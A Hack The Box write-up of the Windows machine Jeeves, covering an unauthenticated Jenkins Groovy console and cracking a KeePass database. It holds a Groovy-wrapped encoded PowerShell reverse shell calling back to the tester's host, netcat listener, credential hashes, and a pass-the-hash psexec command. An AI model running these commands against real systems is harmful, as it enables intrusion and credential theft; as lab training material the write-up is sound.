# Jeeves — Hack The Box Writeup

| Property       | Value                                                                   |
|----------------|-------------------------------------------------------------------------|
| **Machine**    | Jeeves                                                                  |
| **OS**         | Windows (Standalone Server)                                             |
| **IP**         | 10.129.228.112                                                          |
| **Domain**     | WORKGROUP                                                               |
| **Difficulty** | Medium                                                                  |
| **Author**     | PeterTheFlower/Pitiliti1                                                               |
| **Tags**       | IIS, Jetty, Jenkins, Groovy Script Console, Reverse Shell, Credential Harvesting, KeePass, Pass-the-Hash, PsExec, Alternate Data Streams (ADS) |

---

## Summary

Jeeves is a Medium Windows machine that chains a web-application foothold with a local privilege escalation through harvested credentials. The reconnaissance reveals two HTTP services: a static IIS site on port 80 and a Jetty-based Jenkins instance on port 50000. After directory fuzzing exposes the `/askjeeves` Jenkins application, we abuse the unauthenticated **Groovy script console** to execute a base64-encoded PowerShell reverse shell, landing as `jeeves\kohsuke`. Enumerating the filesystem reveals Jenkins' `config.xml` (holding the admin API token and password hash) and a **KeePass** database containing a hashed administrator credential. Cracking the KeePass database yields an NTLM hash that we use with `impacket-psexec` to obtain SYSTEM-level access. The root flag is hidden inside an **Alternate Data Stream** on a decoy `hm.txt` file and is read through PowerShell.

---

## 1. Reconnaissance

### 1.1 Port Scan

```bash
nmap -p- -Pn -v -sV -sC -T4 -oN nmap.txt 10.129.228.112
```

| Port      | State | Service      | Version / Notes                               |
|-----------|-------|--------------|-----------------------------------------------|
| 80/tcp    | open  | HTTP         | Microsoft-IIS/10.0 — Title: **Ask Jeeves**    |
| 135/tcp   | open  | MSRPC        | Microsoft Windows RPC                         |
| 445/tcp   | open  | SMB          | Signing **enabled but not required**          |
| 50000/tcp | open  | HTTP         | Jetty 9.4.z-SNAPSHOT — Title: **Error 404**   |

> **Key observations:**
> - **IIS on port 80** returns a page titled "Ask Jeeves" — worth a quick look but likely just a static placeholder.
> - **Jetty on port 50000** is a Java application server; the `Error 404 Not Found` landing page suggests an application is hosted under a subdirectory rather than at the root.
> - SMB signing is **not required**, but the WORKGROUP workgroup suggests a standalone machine rather than a domain controller.
> - `TRACE` is a supported HTTP method on IIS — noted, though not directly useful here.

### 1.2 Web Enumeration — Port 80

```bash
curl -I http://10.129.228.112
# HTTP/1.1 200 OK
# Server: Microsoft-IIS/10.0
```

![IIS landing page](images_writeup/web80_landing.png)

the error below is an image....
![IIS page content](images_writeup/web80_image.png)

The port 80 site simply serves an image — there are no application endpoints or subdirectories of interest.

> **Dead end — Port 80:**
> Directory brute-forcing against IIS returns nothing useful. The interesting target is clearly the Jetty service on port 50000.

### 1.3 Web Enumeration — Port 50000

![Jetty landing page on port 50000](images_writeup/web50000_portal.png)

Directory fuzzing exposes an application named `askjeeves`:

```bash
ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://10.129.228.112:50000/FUZZ -t 80
# askjeeves               [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 35ms]
```

---

## 2. Initial Access — Jenkins Groovy Script Console

### 2.1 Identifying Jenkins

![Jenkins dashboard](images_writeup/jenkins_dashboard.png)

Browsing to `/askjeeves` reveals a  **Jenkins** dashboard - even when unauthenticated. Under `/script` the **Groovy script console** is reachable, which allows arbitrary server-side code execution.

![Jenkins script console](images_writeup/jenkins_script_console.png)

> **Theory — Jenkins Groovy Script Console:**
> The Jenkins script console (`/script`) is a legitimate administrative feature that evaluates arbitrary Groovy code on the Jenkins controller JVM. When left accessible without authentication, it is a direct remote code execution primitive — an attacker can invoke system commands via `"command".execute()`. This is a classic misconfiguration in older Jenkins deployments.

### 2.2 Crafting the Reverse Shell

We generate a base64-encoded PowerShell reverse shell and wrap it in Groovy so Jenkins executes it on the host:

I used rev shell generator (a great tool for generating rev shells!)
```groovy
def command = 'powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA1AC4AMQA5ADcAIgAsADkAMAAwADEAKQA7...'
def result = ['powershell.exe', '-NoProfile', '-NonInteractive', '-Command', command].execute().text.trim()

println result
```

![Groovy reverse shell execution](images_writeup/groovy_reverse_shell.png)

### 2.3 Catching the Shell

```bash
nc -nlvp 9001
# Listening on 0.0.0.0 9001
# Connection received on 10.129.228.112 49679
whoami
# jeeves\kohsuke
# PS C:\Users\Administrator\.jenkins>
```

We land as `jeeves\kohsuke` in the Jenkins home directory.

---

## 3. Credential Harvesting

### 3.1 Jenkins config.xml

```powershell
PS C:\Users\Administrator\.jenkins> type C:\Users\Administrator\.jenkins\users\*\config.xml
```

```xml
<user>
  <fullName>admin</fullName>
  <properties>
    <jenkins.security.ApiTokenProperty>
      <apiToken>{AQAAABAAAAAwID3cR3pyZaEkaDPU25Z0S+nrU8+gDgB0JEWORJ5L1P2T+zXc/tSs2IVn1ugWLaui54D6yYki4vhXQtGhqUSeFw==}</apiToken>
    </jenkins.security.ApiTokenProperty>
    <hudson.security.HudsonPrivateSecurityRealm_-Details>
      <passwordHash>#jbcrypt:$2a$10$QyIjgAFa7r3x8IMyqkeCluCB7ddvbR7wUn1GmFJNO2jQp2k8roehO</passwordHash>
    </hudson.security.HudsonPrivateSecurityRealm_-Details>
    <jenkins.security.LastGrantedAuthoritiesProperty>
      <roles>
        <string>authenticated</string>
      </roles>
      <timestamp>1509762882255</timestamp>
    </jenkins.security.LastGrantedAuthoritiesProperty>
  </properties>
</user>
```

Jenkins stores the admin **API token** and a bcrypt **password hash** in plaintext-disclosing XML.  Another jenkins instance was run by admin co I thougt I could log in with that credentials and execute commands as administartor, but I couldn't crack the hash and the token didn't work. But I found something else...
### 3.2 Locating the KeePass Database

A recursive search for KeePass databases uncovers one in the user's Documents folder:

```powershell
c:\inetpub>dir C:\*.kdbx /s /b /a
# C:\Users\kohsuke\Documents\CEH.kdbx
```

### 3.3 User Flag (forgot to add it here previously)

```powershell
PS C:\Users\Administrator\.jenkins> type c:\Users\kohsuke\Desktop\user.txt
e3232272596fb47950d59c4cf1e7066a
```

**🚩 User flag obtained.**

We download `CEH.kdbx` to our attacking host for offline cracking.

---

## 4. Credential Extraction — Cracking the KeePass Database

### 4.1 Extracting the Hash

> **Theory — KeePass (`.kdbx`) Format:**
> KeePass databases are encrypted with AES-256, keyed by a master password that is stretched through a KDF (here Argon2/AES). `keepass2john` extracts the verification material into a format John can crack offline. Once the master password is recovered, every stored entry — including NTLM hashes — can be read.

```bash
keepass2john CEH.kdbx > keepass.hash
```

### 4.2 Cracking the Master Password

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt keepass.hash --format=keepass
# Loaded 1 password hash (KeePass [AES/Argon2 256/256 AVX2])
# moonshine1       (CEH)
```

**Cracked master password:** `moonshine1`

![KeePass database opened](images_writeup/keepass_cracked.png)

### 4.3 Extracted Credentials

Opening the database reveals the stored entries. The Jenkins credentials do not work against the host, but the **backup staff** entry holds an NTLM hash:

| Entry        | Secret                                                        |
|--------------|---------------------------------------------------------------|
| Jenkins      | *(does not authenticate)*                                     |
| backup staff | `aad3b435b51404eeaad3b435b51404ee:e0fb1fb85756c24235ff238cbe81fe00` |

---

## 5. Privilege Escalation — Pass-the-Hash to SYSTEM

### 5.1 Authenticating with the Hash

> **Theory — Pass-the-Hash (PtH):**
> The recovered value is an `LM:NT` hash pair. The NT hash is the MD4 of the plaintext password and is accepted directly by NTLM authentication. Tools like `impacket-psexec` submit the hash in place of a password, letting us authenticate as the account without ever knowing the cleartext.

We don't have winrm rights so I will try to get access using smb:

```bash
impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:e0fb1fb85756c24235ff238cbe81fe00 administrator@10.129.228.112
```

The hash belongs to the local **Administrator** account, and PsExec gives us a SYSTEM-level shell.

### 5.2 Locating the Root Flag — Alternate Data Streams


```powershell
C:\Users\Administrator\Desktop> dir /
#  Directory of C:\Users\Administrator\Desktop
# 12/24/2017  02:51 AM                36 hm.txt
# 11/08/2017  09:05 AM               797 Windows 10 Update Assistant.lnk
```


```powershell
C:\Users\Administrator\Desktop> type hm.txt
# The flag is elsewhere.  Look deeper.
```

Looking deeper:

```powershell
C:\Users\Administrator\Desktop> dir /R
#  Directory of C:\Users\Administrator\Desktop
# 12/24/2017  02:51 AM                36 hm.txt
#                                     34 hm.txt:root.txt:$DATA
# 11/08/2017  09:05 AM               797 Windows 10 Update Assistant.lnk
```

The `dir /R` flag reveals that `hm.txt` carries an **Alternate Data Stream** named `root.txt`. Reading the visible file is a decoy:


> **Theory — NTFS Alternate Data Streams (ADS):**
> NTFS allows any file to carry additional named data streams beyond the default `$DATA` stream. These are invisible to a normal `dir` listing and to `type <file>`, and are revealed only with `dir /R`. The conventional way to read a stream is `Get-Content -Stream <name>`, or with the `file:stream:$DATA` syntax.

Reading the hidden stream requires PowerShell rather than the legacy `type` syntax:

```powershell
C:\Users\Administrator\Desktop> powershell -Command "Get-Content -Path 'hm.txt' -Stream 'root.txt'"
afbc5bd4b615a60648cec41c6ac92530
```

**🚩 Root flag obtained.**

---

## 6. Attack Path Summary

```
  Port 80 (IIS)                   Port 50000 (Jetty)
       │                                │
       │ dead end                       │ ffuf → /askjeeves
       │                                ▼
       │                          Jenkins (unauthenticated)
       │                                │
       │                                │ /script Groovy console
       │                                │ base64 PowerShell reverse shell
       │                                ▼
       │                          jeeves\kohsuke
       │                                │
       │                                │ config.xml (API token / hash)
       │                                │ find CEH.kdbx
       │                                │ 🚩 user.txt
       │                                ▼
       │                          keepass2john + John → "moonshine1"
       │                                │
       │                                │ backup staff NTLM hash
       │                                ▼
       │                          PsExec (Pass-the-Hash) → SYSTEM
       │                                │
       │                                │ dir /R → hm.txt:root.txt:$DATA
       │                                ▼
       │                          🚩 root.txt (ADS)
       │                                ▼
       │                          FULL SYSTEM COMPROMISE
```

---

## 7. Tools Used

| Tool             | Purpose                                             |
|------------------|------------------------------------------------------|
| Nmap             | Port scanning, service enumeration                   |
| curl             | HTTP header inspection                              |
| ffuf             | Directory/vhost fuzzing on port 50000               |
| Netcat           | Catching the reverse shell                          |
| Jenkins /script  | Groovy console — remote code execution              |
| keepass2john     | KeePass hash extraction                             |
| John the Ripper  | KeePass master password cracking                    |
| impacket-psexec  | Pass-the-Hash to SYSTEM                             |
| PowerShell       | Reading the Alternate Data Stream                   |

---

## 8. Lessons Learned

1. **The Groovy console is RCE by design** — leaving the Jenkins `/script` console reachable without authentication turns a management feature into a one-click web shell. Jenkins controllers should never be exposed without authentication, and `/script` should be locked down to administrators.

2. **Configuration files leak more than secrets** — Jenkins' `config.xml` disclosed the admin API token and a bcrypt hash, but more importantly the filesystem scan for `.kdbx` files uncovered a password vault protected by weak credentials!!! Enumerating for credential stores (`.kdbx`, `.psafe3`, `.ovpn`, SSH keys) is a high-value habit after any foothold.

3. **A cracked KeePass database is a lateral-movement kit** — one weak master password (`moonshine1`) unlocked an administrative NTLM hash that upgraded a low-privilege service shell to full SYSTEM. Password vaults are only as strong as their master password.

4. **Alternate Data Streams hide data in plain sight** — the root flag was not in a normal file but in an ADS on a decoy `hm.txt`. Always use `dir /R` (or `Get-Item -Stream *`) when a directory's visible contents look intentionally trivial.

5. **Dead ends are informative** — the Jenkins credentials did not authenticate against the host, which correctly pushed us toward the KeePass database instead of fixating on the first set of secrets we found.

---

## References

- [Jenkins — Groovy Script Console Documentation](https://www.jenkins.io/doc/book/managing/script-console/)
- [MITRE ATT&CK — Windows Command Shell (T1059.003)](https://attack.mitre.org/techniques/T1059/003/)
- [MITRE ATT&CK — OS Credential Dumping (T1003)](https://attack.mitre.org/techniques/T1003/)
- [MITRE ATT&CK — Pass the Hash (T1550.002)](https://attack.mitre.org/techniques/T1550/002/)
- [MITRE ATT&CK — Hide Artifacts: NTFS File Attributes (T1564.004)](https://attack.mitre.org/techniques/T1564/004/)
- [HackTricks — Jenkins](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/jenkins.html)
- [HackTricks — Alternate Data Streams](https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/ntfs-alternate-data-streams.html)
- [Impacket — psexec.py](https://github.com/fortra/impacket)
